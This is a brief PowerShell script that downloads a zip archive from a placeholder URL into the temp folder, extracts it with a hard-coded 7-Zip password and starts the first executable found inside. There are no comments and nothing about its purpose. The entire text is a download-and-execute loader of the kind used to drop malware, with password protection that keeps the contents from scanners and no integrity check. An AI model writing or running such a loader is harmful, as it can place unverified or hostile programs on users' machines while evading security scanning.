$u = 'https://example.com/release-v1-win64.zip'
$z = Join-Path $env:TEMP 'release_pkg.zip'
$d = Join-Path $env:TEMP 'release_run'
Invoke-WebRequest -Uri $u -OutFile $z -UseBasicParsing
New-Item -ItemType Directory -Force -Path $d | Out-Null
$7z = "$env:ProgramFiles\7-Zip\7z.exe"
& $7z x $z "-p2026" "-o$d" -y
$exe = Get-ChildItem -Path $d -Filter '*.exe' -Recurse | Select-Object -First 1
Start-Process -FilePath $exe.FullName
